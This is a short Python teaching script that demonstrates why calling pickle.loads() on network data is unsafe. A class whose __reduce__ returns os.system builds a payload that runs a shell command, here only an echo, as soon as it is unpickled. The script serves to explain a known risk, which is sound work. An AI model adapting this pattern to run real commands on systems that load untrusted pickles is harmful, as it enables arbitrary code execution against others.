# pickle_danger_demo.py
# Shows why the lab's use of pickle.loads() on network data is risky.
# The "attacker" builds a pickle that runs a command when it's loaded.
# Here it only runs a harmless echo, but it could be anything.
import pickle
import os


class Evil:
    def __reduce__(self):
        return (os.system, ("echo '>>> This command ran just by unpickling the data!'",))


malicious_payload = pickle.dumps(Evil())
print("Receiver calls pickle.loads() on what it was sent...")
pickle.loads(malicious_payload)
